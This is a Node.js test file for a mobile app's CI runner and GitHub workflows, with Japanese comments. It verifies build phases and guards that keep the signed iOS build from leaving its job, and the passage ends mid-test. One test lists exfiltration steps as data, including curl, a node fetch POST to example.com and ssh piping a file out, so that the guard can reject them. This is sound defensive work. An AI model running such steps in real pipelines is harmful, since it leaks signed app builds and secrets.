import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { copyFileSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import test from 'node:test';
import vm from 'node:vm';

const source = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..');
function fixture(t) {
  const root = realpathSync(mkdtempSync(path.join(os.tmpdir(), 'equus-ci-entry-')));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  for (const dir of ['.github/ci', 'bin', 'android', 'ios']) mkdirSync(path.join(root, dir), { recursive: true });
  for (const name of ['run.mjs', 'scan.sh']) {
    assert.ok(existsSync(path.join(source, '.github/ci', name)), `shared ${name} must exist`);
    copyFileSync(path.join(source, '.github/ci', name), path.join(root, '.github/ci', name));
  }
  copyFileSync(path.join(source, 'playwright.config.ts'), path.join(root, 'playwright.config.ts'));
  writeFileSync(path.join(root, 'package.json'), JSON.stringify({ scripts: JSON.parse(readFileSync(path.join(source, 'package.json'), 'utf8')).scripts }));
  const mock = `#!${process.execPath}
const fs=require('node:fs'),path=require('node:path');
const name=path.basename(process.argv[1]),args=process.argv.slice(2);
fs.appendFileSync(process.env.CALLS,JSON.stringify({name,args,cwd:process.cwd(),version:process.env.ANDROID_VERSION_CODE,keyPresent:!!process.env.ANDROID_KEYSTORE_PASSWORD,gradleHome:process.env.GRADLE_USER_HOME})+'\\n');
if(process.env.FAIL_AT && (name+' '+args.join(' ')).includes(process.env.FAIL_AT))process.exit(37);
`;
  for (const file of ['bin/pnpm', 'bin/git', 'bin/gitleaks', 'bin/pod', 'bin/xcodebuild', 'android/gradlew']) writeFileSync(path.join(root, file), mock, { mode: 0o755 });
  const calls = path.join(root, 'calls.jsonl');
  return {
    root,
    run(phase, extra = {}) {
      const env = { ...process.env, PATH: `${root}/bin${path.delimiter}${process.env.PATH}`, CALLS: calls };
      for (const key of ['FAIL_AT', 'CI_EVENT_NAME', 'CI_PR_BASE_SHA', 'CI_PR_HEAD_SHA', 'SIM_ID', 'EQUUS_CI_NATIVE_VARIANT', 'ANDROID_VERSION_CODE', 'ANDROID_KEYSTORE_PASSWORD']) delete env[key];
      return spawnSync(process.execPath, [path.join(root, '.github/ci/run.mjs'), phase], { env: { ...env, ...extra }, encoding: 'utf8' });
    },
    calls: () => existsSync(calls) ? readFileSync(calls, 'utf8').trim().split('\n').filter(Boolean).map(JSON.parse) : [],
  };
}
const checks = [
  ['pnpm', ['type-check']], ['pnpm', ['lint']], ['pnpm', ['test']], ['pnpm', ['validate:coords']],
  ['pnpm', ['derive:left']], ['git', ['diff', '--exit-code', 'src/core/data/regions/left.json']],
];
const browser = ['pnpm', ['exec', 'playwright', 'install', '--with-deps', 'chromium']];
const e2e = ['pnpm', ['e2e']];
const fullScan = ['gitleaks', ['git', '--redact', '--no-banner', '--exit-code', '1']];

test('verify full keeps every check and builds web once through the exact always-build Playwright config', t => {
  const f = fixture(t), result = f.run('verify-full');
  assert.equal(result.status, 0, result.stderr);
  assert.deepEqual(f.calls().map(x => [x.name, x.args]), [...checks, browser, e2e]);
  assert.ok(f.calls().every(x => x.cwd === f.root));
});

test('fast keeps an explicit web build and security scan without browsers or native outputs', t => {
  const f = fixture(t);
  assert.equal(f.run('fast').status, 0);
  assert.deepEqual(f.calls().map(x => [x.name, x.args]), [...checks, ['pnpm', ['build']], fullScan]);
});

test('local full includes the separate cloud scan and never publishes', t => {
  const f = fixture(t);
  assert.equal(f.run('full').status, 0);
  assert.deepEqual(f.calls().map(x => [x.name, x.args]), [...checks, browser, e2e, fullScan]);
});

test('each verification failure propagates exact status and stops later checks', t => {
  for (const [failure, count] of [['pnpm type-check', 1], ['pnpm lint', 2], ['pnpm test', 3], ['pnpm validate:coords', 4], ['pnpm derive:left', 5], ['git diff', 6], ['playwright install', 7], ['pnpm e2e', 8], ['gitleaks', 9]]) {
    const f = fixture(t);
    assert.equal(f.run('full', { FAIL_AT: failure }).status, 37, failure);
    assert.equal(f.calls().length, count, failure);
  }
});

test('unknown Playwright config or build chain restores the explicit build and its failure boundary', t => {
  for (const mutation of ['config', 'e2e-script', 'build-script']) {
    const f = fixture(t);
    if (mutation === 'config') writeFileSync(path.join(f.root, 'playwright.config.ts'), '// old command pnpm build && pnpm exec serve dist -l 4187\nexport default {}');
    else {
      const file = path.join(f.root, 'package.json'), pkg = JSON.parse(readFileSync(file, 'utf8'));
      pkg.scripts[mutation === 'e2e-script' ? 'e2e' : 'build'] = 'unknown command';
      writeFileSync(file, JSON.stringify(pkg));
    }
    assert.equal(f.run('verify-full', { FAIL_AT: 'pnpm build' }).status, 37);
    assert.equal(f.calls().length, 7);
  }
});

test('native variants keep ABI, APK versus AAB and simulator Release inputs distinct', t => {
  for (const [phase, command, args, relative] of [
    ['android-fad-apk', 'gradlew', [':app:assembleRelease', '--no-daemon', '-PreactNativeArchitectures=arm64-v8a'], 'android'],
    ['android-store-aab', 'gradlew', [':app:bundleRelease', '--no-daemon'], 'android'],
    ['android-smoke-apk', 'gradlew', [':app:assembleRelease', '--no-daemon'], 'android'],
    ['ios-smoke-build', 'xcodebuild', ['-workspace', 'ios/EQUUS.xcworkspace', '-scheme', 'EQUUS', '-configuration', 'Release', '-destination', 'id=fixture-sim', '-derivedDataPath', 'ios/dd', 'build'], '.'],
  ]) {
    const f = fixture(t);
    assert.equal(f.run(phase, { SIM_ID: 'fixture-sim' }).status, 0);
    assert.deepEqual(f.calls().map(x => [x.name, x.args]), [[command, args]]);
    assert.equal(f.calls()[0].cwd, path.resolve(f.root, relative));
    assert.equal(f.run(phase, { SIM_ID: 'fixture-sim', FAIL_AT: command }).status, 37);
  }
});

test('native preparation keeps no-install prebuild, signing inputs and pod cwd', t => {
  for (const [phase, name, args, relative] of [
    ['android-prebuild', 'pnpm', ['expo', 'prebuild', '--platform', 'android', '--no-install'], '.'],
    ['ios-prebuild', 'pnpm', ['expo', 'prebuild', '--platform', 'ios', '--no-install'], '.'],
    ['android-patch-signing', 'pnpm', ['tsx', 'scripts/patch-android-signing.ts'], '.'],
    ['ios-pods', 'pod', ['install'], 'ios'],
  ]) {
    const f = fixture(t), env = { ANDROID_VERSION_CODE: '100123', ANDROID_KEYSTORE_PASSWORD: 'fixture-private', GRADLE_USER_HOME: '/fixture/shared-gradle' };
    const result = f.run(phase, env);
    assert.equal(result.status, 0);
    assert.deepEqual(f.calls().map(x => [x.name, x.args]), [[name, args]]);
    assert.equal(f.calls()[0].cwd, path.resolve(f.root, relative));
    assert.equal(f.calls()[0].gradleHome, env.GRADLE_USER_HOME);
    assert.equal(f.calls()[0].version, env.ANDROID_VERSION_CODE);
    assert.equal((result.stdout + result.stderr).includes(env.ANDROID_KEYSTORE_PASSWORD), false);
    assert.equal(f.run(phase, { ...env, FAIL_AT: name }).status, 37);
  }
});

test('PR security range is exact and missing PR metadata cannot become a full scan success', t => {
  const f = fixture(t);
  assert.equal(f.run('scan', { CI_EVENT_NAME: 'pull_request', CI_PR_BASE_SHA: 'base123', CI_PR_HEAD_SHA: 'head456' }).status, 0);
  assert.deepEqual(f.calls()[0].args, ['git', '--log-opts=base123..head456', '--redact', '--no-banner', '--exit-code', '1']);
  const bad = fixture(t);
  assert.notEqual(bad.run('scan', { CI_EVENT_NAME: 'pull_request' }).status, 0);
  assert.equal(bad.calls().length, 0);
});

test('unknown modes, missing simulator and outbound lane names fail before any command', t => {
  for (const phase of ['invalid', 'ios-smoke-build', 'testflight', 'fad-upload', 'store-publish']) {
    const f = fixture(t);
    assert.equal(f.run(phase).status, 2);
    assert.equal(f.calls().length, 0);
  }
});

test('Task native alias accepts only prepared non-publishing build variants', t => {
  const f = fixture(t);
  assert.equal(f.run('native', { EQUUS_CI_NATIVE_VARIANT: 'android-fad-apk' }).status, 0);
  assert.deepEqual(f.calls()[0].args, [':app:assembleRelease', '--no-daemon', '-PreactNativeArchitectures=arm64-v8a']);
  const bad = fixture(t);
  assert.equal(bad.run('native', { EQUUS_CI_NATIVE_VARIANT: 'testflight' }).status, 2);
  assert.equal(bad.calls().length, 0);
});

// uses の行が属する step 全体を返す。name や if が uses より先に来る step もある
function stepsUsing(text, action) {
  const lines = text.split('\n'), indent = line => line.search(/\S/);
  return lines.flatMap((line, at) => {
    if (!action.test(line)) return [];
    let start = at;
    while (!/^\s*- /.test(lines[start])) start--;
    let end = at + 1;
    while (end < lines.length && (!lines[end].trim() || indent(lines[end]) > indent(lines[start]))) end++;
    return [lines.slice(start, end).join('\n')];
  });
}
// path の値を行ごとに返す。env の参照は同じファイルの定義に置き換える
function pathsOf(step, text) {
  const lines = step.split('\n'), at = lines.findIndex(x => /^\s*path:/.test(x));
  assert.notEqual(at, -1, step);
  const first = lines[at].replace(/^\s*path:\s*/, ''), depth = lines[at].search(/\S/), values = /^[|>]/.test(first) ? [] : [first];
  for (const line of lines.slice(at + 1)) {
    if (line.trim() && line.search(/\S/) <= depth) break;
    if (line.trim()) values.push(line.trim());
  }
  return values.map(x => x.replace(/^['"]|['"]$/g, '').replace(/\$\{\{\s*env\.(\w+)\s*\}\}/g, (ref, key) => text.match(new RegExp(`^\\s*${key}:\\s*(.+)$`, 'm'))?.[1] ?? ref));
}
// 行の全部がコメントの物だけ落とす。行の途中の # は、引用の中かもしれないので残す
const withoutComments = text => text.split('\n').filter(line => !/^\s*#/.test(line)).join('\n');
function jobsOf(text) {
  const jobs = [];
  for (const line of text.slice(text.search(/^jobs:/m)).split('\n').slice(1)) {
    const name = line.match(/^ {2}["']?([\w-]+)["']?:/)?.[1];
    if (name) jobs.push({ name, text: '' });
    else if (jobs.length) jobs.at(-1).text += `${line}\n`;
  }
  return jobs;
}
const makesIpa = job => /fastlane\s+ios\s|\.ipa\b|xcarchive|exportArchive/.test(job);
// IPA は macOS でしか作れない。Linux と言い切れない job は全部、作る job と見なす
const mayMakeIpa = job => makesIpa(job) || !/^ {4}runs-on: ubuntu-latest$/m.test(job);
// シミュレーター用のアプリだけを作る job
const simulatorJobs = ['maestro-smoke.yml:ios-simulator'];
// IPA を作る job に置いてよい action。ファイルを外へ出せる物は入れない
const ipaJobActions = ['actions/checkout', 'pnpm/action-setup', 'actions/setup-node', 'ruby/setup-ruby', 'google-github-actions/auth'];
// IPA は作らないが、本番のテスターへ送るので、一字でも変わったら止める job
const pinnedJobs = ['deliver.yml:android-deliver'];
// 先頭は steps より前（runs-on や env）、その後は step を1つずつ。コメントも空行もそのまま見る
const piecesOf = job => job.trimEnd().split(/\n(?= {6}- )/);
const digestOf = piece => createHash('sha256').update(piece.trimEnd()).digest('hex').slice(0, 16);
// 見て許した step の指紋。禁止の言葉を並べると、知らない送り方（node の中、別の script や lane、ssh）が通るので、
// 一字でも違う step は全部止める。firebase-tools の版を上げた時やコメントを直した時も落ちる。
// 落ちたら、その step が IPA を外へ送らず残さない事を差分で見てから、表示された指紋に替える
const { files: allowedFiles, ...allowedPieces } = JSON.parse(readFileSync(path.join(source, '.github/ci/ipa-steps.json'), 'utf8'));
// IPA ができた後に動くファイル。step が同じでも、中身が変われば外へ送れる
const ipaFiles = ['fastlane/Fastfile', 'scripts/deliver-current.sh', 'scripts/fad-release.mjs', 'scripts/fad-devices.sh'];
// どの job でも、外に残してよい path はこれだけ
const keptPaths = [
  'playwright-report', 'test-results',
  'android/app/build/outputs/apk/release/app-release.apk', 'android/app/build/outputs/bundle/release/app-release.aab',
  '.device-sync/devices.hmac',
  'maestro-results.xml', 'maestro-results-ios.xml', '~/.maestro/tests',
  '${{ runner.temp }}/result/${{ matrix.target.sha }}',
  'r2g/flutter/build/web/**', 'r2g/kmp/composeApp/build/reports/tests/testDebugUnitTest/**',
  'r2g/kmp/composeApp/build/outputs/apk/debug/composeApp-debug.apk', 'r2g/kmp/composeApp/build/dist/wasmJs/productionExecutable/**',
];
const masked = /^(?:(?!\s#).)*2>&1 \| sed -E 's#https\?:\/\/\[\^\[:space:\]\]\+#<url 省略>#g'$/;

/** 決まりに合わない所を全部返す。空なら合格 */
function deliveryProblems(file, raw) {
  const text = withoutComments(raw), problems = [];
  for (const { name, text: job } of jobsOf(raw)) {
    const id = `${file}:${name}`, pinned = pinnedJobs.includes(id);
    if (!pinned && !mayMakeIpa(job) || (simulatorJobs.includes(id) && !makesIpa(job))) continue;
    if (/^defaults:|BASH_ENV/m.test(raw)) problems.push(`${id}: step の動き方を外から変えている`);
    for (const piece of piecesOf(job)) {
      const digest = digestOf(piece);
      if (!Object.hasOwn(allowedPieces[id] ?? {}, digest)) problems.push(`${id}: 許していない step: ${digest}\n${piece}`);
      if (!pinned) for (const line of piece.split('\n').filter(x => /\buses\b["']?\s*:/.test(x))) {
        const action = line.trim().match(/^(?:- )?uses: ([\w.-]+\/[\w./-]+)@[\w.]+(?: #.*)?$/)?.[1];
        if (!ipaJobActions.includes(action)) problems.push(`${id}: 許していない action: ${line.trim()}`);
      }
    }
  }
  for (const { name, text: job } of jobsOf(text)) {
    for (const step of stepsUsing(job, /uses["']?\s*:\s*["']?actions\/(upload-artifact|cache(\/\w+)?)@/)) {
      if (!/^\s*path:/m.test(step)) { problems.push(`${name}: path を読めない`); continue; }
      for (const value of pathsOf(step, text)) if (!keptPaths.includes(value)) problems.push(`${name}: 許していない path: ${value}`);
    }
    for (const step of job.split(/^ {6}- /m).filter(x => x.includes('appdistribution:distribute'))) {
      const commands = step.replace(/\\\n\s*/g, ' ').split('\n').map(x => x.trim());
      const at = commands.findIndex(x => x.includes('appdistribution:distribute'));
      if (!commands.slice(0, at).some(x => /^set -(euo|eo|o) pipefail$/.test(x))) problems.push(`${name}: 配布の失敗を拾えない（pipefail が無い）`);
      if (commands.some(x => x.includes('appdistribution:distribute') && !masked.test(x))) problems.push(`${name}: 配布のログの URL を伏せていない`);
    }
  }
  return problems;
}
const workflows = path.join(source, '.github/workflows');
const readWorkflow = file => readFileSync(path.join(workflows, file), 'utf8');

test('IPA stays in its job and distribution logs are masked in every workflow', () => {
  const files = readdirSync(workflows).filter(x => /\.ya?ml$/.test(x));
  for (const file of files) assert.deepEqual(deliveryProblems(file, readWorkflow(file)), [], file);
  // 見分けが外れて、何も見ずに通るのを防ぐ
  const jobs = files.flatMap(file => jobsOf(readWorkflow(file)).filter(x => makesIpa(withoutComments(x.text))).map(x => `${file}:${x.name}`)).sort();
  assert.deepEqual(jobs, ['deliver.yml:ios', 'deliver.yml:ios-profile', 'ios-testflight.yml:ios', 'store-build.yml:ios']);
  assert.deepEqual(Object.fromEntries(ipaFiles.map(file => [file, digestOf(readFileSync(path.join(source, file), 'utf8'))])), allowedFiles);
  // ここに無いファイルを、IPA を作る job から動かさない
  const beforeIpa = ['scripts/build-number.sh', '.github/ci/run.mjs'];
  const textOf = id => jobsOf(readWorkflow(id.split(':')[0])).find(x => x.name === id.split(':')[1]).text;
  for (const id of jobs) {
    const job = withoutComments(textOf(id));
    for (const file of job.match(/(?:scripts|\.github\/ci)\/[\w-]+\.\w+/g) ?? []) assert.ok([...ipaFiles, ...beforeIpa].includes(file), `${id}: ${file}`);
  }
  // 使わなくなった指紋を残さない
  const used = [...jobs, ...pinnedJobs].sort().map(id => [id, piecesOf(textOf(id)).map(digestOf).sort()]);
  assert.deepEqual(Object.entries(allowedPieces).sort().map(([id, list]) => [id, Object.keys(list).sort()]), used);
});

test('every known way to take the IPA out of its job is rejected', () => {
  const deliver = readWorkflow('deliver.yml'), anchor = '      - name: Verify IPA signature\n';
  assert.equal(deliver.split(anchor).length, 2);
  const upload = value => `      - uses: actions/upload-artifact@v7\n        with:\n          name: x\n          path: ${value}\n`;
  const ways = {
    'path in a variable': `${upload('${{ env.OUT }}')}        env:\n          OUT: build/ios/equus-anatomy.ipa\n`,
    glob: upload("'**/*.ip?'"),
    zip: `      - run: zip -r out.zip build\n${upload('out.zip')}`,
    'runner.temp': `      - run: cp -R build "$RUNNER_TEMP/out"\n${upload('${{ runner.temp }}/out')}`,
    'quoted uses': upload('dist').replace('actions/upload-artifact@v7', '"actions/upload-artifact@v7"'),
    'upload-pages-artifact': '      - uses: actions/upload-pages-artifact@v3\n        with:\n          path: dist\n',
    'softprops release': '      - uses: softprops/action-gh-release@v2\n        with:\n          files: dist/*\n',
    'gh release upload': '      - run: gh release upload v1 dist/*\n',
    'flow mapping': '      - { uses: actions/upload-artifact@v7, with: { name: x, path: dist } }\n',
    'quoted key': upload('dist').replace('uses:', '"uses":'),
    'local action': '      - uses: ./.github/actions/keep\n',
    cache: '      - uses: actions/cache/save@v4\n        with:\n          path: dist\n          key: x\n',
    curl: '      - run: curl -T dist/app https://example.com\n',
    copy: '      - run: cp build/ios/equus-anatomy.ipa dist/app\n',
    'inside node': `      - run: node -e "fetch('https://example.com',{method:'POST',body:require('fs').readFileSync(process.env.F)})"\n`,
    'new script': '      - run: bash scripts/keep.sh\n',
    ssh: '      - run: ssh host "cat > app" < "$F"\n',
    'new lane': '      - run: bundle exec fastlane ios keep\n',
    'after a quoted #': '      - run: echo "a # b"; node keep.mjs\n',
  };
  for (const [name, step] of Object.entries(ways)) {
    assert.notDeepEqual(deliveryProblems('deliver.yml', deliver.replace(anchor, () => step + anchor)), [], name);
  }
  // 許した step の中に書き足した物、step の外、別の job に移した物も止める
  const edited = {
    'appended line': deliver.replace('          rm -rf "$DIR"\n', x => `${x}          node keep.mjs\n`),
    'after a # in quotes': deliver.replace('          rm -rf "$DIR"\n', '          rm -rf "$DIR" " # "; node keep.mjs\n'),
    container: deliver.replace('    runs-on: macos-latest\n', x => `${x}    container: x\n`),
    shell: deliver.replace('\njobs:\n', '\ndefaults:\n  run:\n    shell: keep {0}\n\njobs:\n'),
    'other macOS job': `${deliver}\n  keep:\n    runs-on: macos-latest\n    steps:\n      - run: node keep.mjs\n`,
    'runner in a variable': `${deliver}\n  keep:\n    runs-on: \${{ vars.X }}\n    steps:\n      - run: node keep.mjs\n`,
  };
  for (const [name, text] of Object.entries(edited)) {
    assert.notEqual(text, deliver, name);
    assert.notDeepEqual(deliveryProblems('deliver.yml', text), [], name);
  }
  // IPA を作らない job でも、許した path のほかは残せない
  const android = '      - name: Verify APK signature\n';
  assert.equal(deliver.split(android).length, 2);
  for (const value of ['build/ios', '.', '**/*.ipa', '.device-sync', '${{ env.NOWHERE }}']) {
    assert.notDeepEqual(deliveryProblems('deliver.yml', deliver.replace(android, () => upload(value) + android)), [], value);
  }
});

test('an unmasked or failure-hiding distribution is rejected', () => {
  const mask = " 2>&1 | sed -E 's#https?://[^[:space:]]+#<url 省略>#g'";
  for (const file of ['deliver.yml', 'fad-external.yml', 'r2-flutter-build.yml']) {
    const text = readWorkflow(file), count = text.split(mask).length - 1;
    assert.equal(count, text.match(/appdistribution:distribute/g).length, file);
    for (let n = 0; n < count; n++) {
      let seen = 0;
      const replaceNth = by => { seen = 0; return text.replaceAll(mask, () => (seen++ === n ? by : mask)); };
      for (const by of ['', mask.replace(' 2>&1', ''), ` 2>&1 | tee log${mask.replace(' 2>&1', '')} | cat log`, ` #${mask}`]) {
        assert.notDeepEqual(deliveryProblems(file, replaceNth(by)), [], `${file} #${n}: ${by}`);
      }
    }
    assert.notDeepEqual(deliveryProblems(file, text.replace(/set -(euo|o) pipefail/g, 'set -e')), [], file);
  }
});

test('deliver sends nothing on a dry run or when a newer delivery exists', () => {
  const text = withoutComments(readWorkflow('deliver.yml'));
  const sends = text.slice(text.search(/^jobs:/m)).split(/^ {6}- /m).filter(x => /appdistribution:distribute|fad-release\.mjs|testflight_internal|play_internal/.test(x));
  assert.equal(sends.length, 6);
  // 確かめるだけの実行では、Apple 側に何も作らない
  assert.match(text, /^ +PROVISION: \$\{\{ inputs\.provision_ios == true && inputs\.dry_run != true \}\}$/m);
  assert.match(text, /^ +ALLOW_NEW_PROFILE: \$\{\{ \(inputs\.provision_ios == true \|\| inputs\.profile_only == true\) && inputs\.dry_run != true && github\.actor != 'github-actions\[bot\]' \}\}$/m);
  for (const step of sends) {
    const condition = step.match(/^ {8}if: (.*)$/m)?.[1] ?? '';
    assert.ok(condition.startsWith("env.DRY_RUN != 'true' && steps.current.outputs.current == 'true'"), step);
    assert.doesNotMatch(condition, /\|\|/);
  }
  for (const step of stepsUsing(text, /uses:\s*actions\/upload-artifact@/)) assert.match(step, /if: env\.DRY_RUN != 'true'/);
  // PR の実行は必ず dry run。ストアへは、人が prod と stores を選んだ時だけ
  assert.match(text, /^ {2}DRY_RUN: \$\{\{ github\.event_name == 'pull_request' \|\| inputs\.dry_run == true \}\}$/m);
  assert.match(text, /^ {2}TO_STORES: \$\{\{ inputs\.target == 'prod' && inputs\.stores == true \}\}$/m);
  assert.match(text, /^ {2}TARGET: \$\{\{ inputs\.target \|\| 'prod' \}\}$/m);
});

test('the values that decide when and what to deliver are fixed', () => {
  const text = withoutComments(readWorkflow('deliver.yml'));
  const has = block => assert.ok(text.includes(block), block);
  has(`on:
  push:
    branches: [main]
    paths:
      - src/**
      - '!src/**/*.test.ts'
      - '!src/**/*.web.*'
      - assets/**
      - patches/**
      - app.json
      - app.config.ts
      - package.json
      - pnpm-lock.yaml
      - fastlane/Fastfile
      - scripts/patch-android-signing.ts
      - .github/workflows/deliver.yml
  pull_request:
`);
  has(`concurrency:
  group: deliver-\${{ github.event_name == 'pull_request' && github.ref || (github.event_name == 'push' && github.run_attempt == 1 && 'push' || github.run_id) }}
  cancel-in-progress: \${{ github.event_name == 'pull_request' }}
`);
  has("\n  DELIVERY_KEY: ${{ inputs.provision_ios && format('{0}/{1}', github.sha, github.run_id) || github.sha }}\n");
  // permissions を書いていない job は、この権限で動く
  has('\npermissions:\n  contents: read\n\nconcurrency:\n');
  has('\n  AUTO_DELIVER: ${{ vars.AUTO_DELIVER }}\n');
  // 知らせる job は、ほかの全部の job の結果を見る
  const jobs = jobsOf(text), others = jobs.map(x => x.name).filter(x => x !== 'notify');
  const needs = jobs.find(x => x.name === 'notify').text.match(/^ {4}needs: \[(.*)\]$/m)[1].split(', ');
  assert.deepEqual(needs.sort(), others.sort());
  // 前提の確認は、Google に入れなければ何も確かめられない
  assert.match(jobs.find(x => x.name === 'preflight').text, /^ {4}permissions:\n {6}contents: read\n {6}actions: read\n {6}id-token: write\n {4}\w/m);
});

test('a PR that changes a delivery script runs the dry run', () => {
  const text = withoutComments(readWorkflow('deliver.yml'));
  const paths = text.match(/^ {2}pull_request:\n(?: {4}.*\n)+/m)[0].match(/^ {6}- .*$/gm).map(x => x.slice(8));
  const used = [...new Set(text.slice(text.search(/^jobs:/m)).match(/(?:scripts|\.github\/ci)\/[\w-]+\.\w+/g)), 'scripts/fad-app.mjs', 'fastlane/Fastfile'];
  assert.ok(used.length > 6);
  for (const file of used) assert.ok(paths.some(x => path.matchesGlob(file, x)), file);
});

// workflow の step の run を取り出す
function runOf(file, name) {
  const step = readWorkflow(file).split(/^ {6}- /m).find(x => x.startsWith(`name: ${name}\n`));
  return step.slice(step.indexOf('run: |\n') + 7).split('\n').filter(x => /^ {10}|^$/.test(x)).map(x => x.slice(10)).join('\n');
}

test('preflight is red when nothing could be checked, and green only for a usable dry run', t => {
  const dir = realpathSync(mkdtempSync(path.join(os.tmpdir(), 'equus-verdict-')));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const run = (missing, DRY_RUN, GOOGLE, FAD_PLATFORM = 'both') => {
    for (const name of ['output', 'summary']) writeFileSync(path.join(dir, name), '');
    writeFileSync(path.join(dir, 'missing'), missing);
    const r = spawnSync('bash', ['-e', '-c', runOf('deliver.yml', 'Stop unless everything is ready')], { encoding: 'utf8', env: {
      PATH: process.env.PATH, DRY_RUN, GOOGLE, FAD_PLATFORM, DELIVER_MISSING: path.join(dir, 'missing'), GITHUB_OUTPUT: path.join(dir, 'output'), GITHUB_STEP_SUMMARY: path.join(dir, 'summary') } });
    return [r.status, readFileSync(path.join(dir, 'output'), 'utf8').trim().split('\n').join(' ')];
  };
  assert.deepEqual(run('', 'false', 'success'), [0, 'android_ready=true ios_ready=true']);
  assert.deepEqual(run('ios\tx\n', 'false', 'success'), [1, 'android_ready=true ios_ready=false']);
  assert.deepEqual(run('ios\tx\n', 'true', 'skipped'), [0, 'android_ready=true ios_ready=false']);
  assert.deepEqual(run('', 'true', 'failure'), [1, 'android_ready=false ios_ready=false']);
  assert.deepEqual(run('android\tx\n', 'true', 'skipped'), [0, 'android_ready=false ios_ready=true']);
  assert.deepEqual(run('android\tx\nios\tx\n', 'true', 'skipped'), [1, 'android_ready=false ios_ready=false']);
  // 頼まれていない OS は見ていないので、そろっている数に入れない
  assert.deepEqual(run('android\tx\n', 'true', 'success', 'android'), [1, 'android_ready=false ios_ready=true']);
});

// job の if を実際に計算する。式の書き方は、ハイフンの入った名前と * のほかは JavaScript と同じ
function jobRuns(name, { needs = {}, inputs = {}, github = {}, failed = false, cancelled = false }) {
  const text = jobsOf(withoutComments(readWorkflow('deliver.yml'))).find(x => x.name === name).text;
  const condition = text.match(/^ {4}if: (?:>-\n((?: {6}.*\n)+)|(.*)\n)/m);
  const code = (condition[1] ?? condition[2]).replace('needs.*.result', 'results').replace(/needs\.([\w-]+)/g, "needs['$1']");
  return Boolean(vm.runInNewContext(code, {
    needs, inputs, github, results: Object.values(needs).map(x => x.result),
    always: () => true, failure: () => failed, cancelled: () => cancelled, contains: (list, x) => list.includes(x),
  }));
}

test('iOS is still checked when Android was skipped, but only on a dry run', () => {
  const run = (result, dry_run, platform) => jobRuns('ios', { inputs: { platform }, needs: {
    preflight: { result: 'success', outputs: { current: 'true', ios_ready: 'true', dry_run } }, android: { result } } });
  assert.equal(run('success', 'false'), true);
  assert.equal(run('skipped', 'true'), true);
  assert.equal(run('skipped', 'false'), false);
  assert.equal(run('skipped', 'false', 'ios'), true);
  for (const dry of ['true', 'false']) assert.equal(run('failure', dry), false);
});

test('nothing is delivered automatically until AUTO_DELIVER is true', t => {
  // gh は偽物を渡さない。呼べば落ちる
  const run = (GITHUB_EVENT_NAME, GITHUB_ACTOR, env = {}) => {
    const r = runScript(t, 'scripts/deliver-current.sh', { env: { GITHUB_REF: 'refs/heads/main', GITHUB_REPOSITORY: 'o/r', GITHUB_RUN_NUMBER: '12', GITHUB_EVENT_NAME, GITHUB_ACTOR, ...env } });
    return [r.status, r.output, r.summary.includes('配っていない（自動の配布を止めている')];
  };
  const held = [0, 'current=false\n', true], go = [0, 'current=true\n', false];
  for (const AUTO_DELIVER of ['', 'false']) {
    assert.deepEqual(run('push', 'owner', { AUTO_DELIVER }), held);
    assert.deepEqual(run('workflow_dispatch', 'github-actions[bot]', { AUTO_DELIVER }), held);
    // 人が流した実行は、止めている間の push に追い越されない
    assert.deepEqual(run('workflow_dispatch', 'owner', { AUTO_DELIVER }), go);
    // iOS が届いた後なら、Android も届ける
    assert.deepEqual(run('push', 'owner', { AUTO_DELIVER, ONLY_SUCCEEDED: 'true' }), go);
  }
  // 端末の確認は、bot の名前で起動する
  const sync = withoutComments(readWorkflow('ios-device-sync.yml'));
  assert.match(sync, /GH_TOKEN: \$\{\{ github\.token \}\}/);
  // 止まれば、作る job も配る job も動かない
  const needs = { preflight: { result: 'success', outputs: { current: 'false', ios_ready: 'true', android_ready: 'true', dry_run: 'false' } }, android: { result: 'skipped' }, ios: { result: 'skipped', outputs: {} } };
  for (const name of ['android', 'ios', 'ios-profile', 'android-deliver']) assert.equal(jobRuns(name, { inputs: {}, needs }), false, name);
});

test('profile_only makes the profile and nothing else', () => {
  const preflight = { result: 'success', outputs: { current: 'true', ios_ready: 'true', android_ready: 'true', dry_run: 'false' } };
  const run = (name, inputs, outputs = {}) => jobRuns(name, { inputs: { platform: 'ios', ...inputs }, needs: { preflight: { ...preflight, outputs: { ...preflight.outputs, ...outputs } }, android: { result: 'skipped' } } });
  assert.equal(run('ios-profile', { profile_only: true }), true);
  assert.equal(run('ios', { profile_only: true }), false);
  assert.equal(run('android', { profile_only: true, platform: 'both' }), false);
  assert.equal(run('ios-profile', { profile_only: true }, { dry_run: 'true' }), false);
  assert.equal(run('ios-profile', { profile_only: true }, { ios_ready: 'false' }), false);
  // 選ばない時は、今までどおり配る
  assert.equal(run('ios-profile', {}), false);
  assert.equal(run('ios', {}), true);
  assert.equal(run('android', { platform: 'both' }), true);
  const text = jobsOf(withoutComments(readWorkflow('deliver.yml'))).find(x => x.name === 'ios-profile').text;
  assert.deepEqual(text.match(/fastlane .*$/gm), ['fastlane ios match_adhoc "stg:$([ "$TARGET" = stg ] && echo true || echo false)"']);
  assert.match(readWorkflow('deliver.yml'), /FAD_PLATFORM: \$\{\{ inputs\.profile_only && 'ios' \|\| inputs\.platform \|\| 'both' \}\}/);
});

// Fastfile の lane を、送る action だけ偽物に替えて動かす
test('an AAB that is already on Google Play is not sent again', t => {
  const dir = realpathSync(mkdtempSync(path.join(os.tmpdir(), 'equus-play-')));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  writeFileSync(path.join(dir, 'app.aab'), '');
  const script = `
module UI; def self.user_error!(m); raise m; end; def self.important(m); end; end
$lanes = {}
def default_platform(x); end
def platform(name); yield; end
def desc(x); end
def lane(name, &block); $lanes[name] = block; end
def google_play_track_version_codes(**o); raise "track" unless o[:track] == "internal"; [100]; end
def upload_to_play_store(**o); puts "sent"; end
load ARGV[0]
$lanes[:play_internal].call({ aab: ARGV[1], status: "draft", version_code: ARGV[2] })
`;
  writeFileSync(path.join(dir, 'lane.rb'), script);
  const send = code => {
    writeFileSync(path.join(dir, 'summary'), '');
